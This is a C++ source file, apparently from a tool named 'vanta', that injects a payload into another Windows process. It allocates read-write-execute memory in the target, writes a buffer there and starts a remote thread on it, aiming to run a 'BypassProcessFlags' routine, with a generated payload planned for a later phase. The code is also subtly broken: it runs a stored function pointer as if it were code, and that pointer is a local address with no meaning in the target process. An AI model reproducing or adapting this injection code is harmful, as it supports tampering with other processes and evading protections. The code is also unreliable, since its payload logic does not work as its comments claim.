#include "vanta.h"

#include <iostream>
#include <string>

// Stub for RemoteThread injection
bool InjectRemoteThread(HANDLE hProcess, LPVOID code, SIZE_T size) {
    SIZE_T sizeNeeded = size + 4096;
    LPVOID targetAddr = VirtualAllocEx(hProcess, NULL, sizeNeeded,
        MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);

    if (!targetAddr) {
        std::cerr << "[V] VirtualAllocEx failed" << std::endl;
        return false;
    }

    WriteProcessMemory(hProcess, targetAddr, code, size, NULL);
    
    HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0,
        (LPTHREAD_START_ROUTINE)targetAddr, NULL, 0, NULL);

    if (!hThread) {
        std::cerr << "[V] CreateRemoteThread failed" << std::endl;
        VirtualFreeEx(hProcess, targetAddr, 0, MEM_RELEASE);
        return false;
    }

    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);

    return true;
}

// Payload: invoke BypassProcessFlags in target (stub).
// Fixes: sizeof(function type) is ill-formed; write the function pointer
// as the payload's first 8 bytes. Phase 2 replaces this with generated
// position-independent payload code.
int InjectBypassPayload(HANDLE hProcess) {
    LPVOID payload = VirtualAlloc(nullptr, 4096, MEM_COMMIT, PAGE_READWRITE);
    if (!payload) return -1;

    LPVOID fn = reinterpret_cast<LPVOID>(&BypassProcessFlags);
    memcpy(payload, &fn, sizeof(fn));

    if (InjectRemoteThread(hProcess, payload, 4096)) {
        std::cout << "[V] Injected bypass payload" << std::endl;
    }

    VirtualFree(payload, 0, MEM_RELEASE);
    return 0;
}
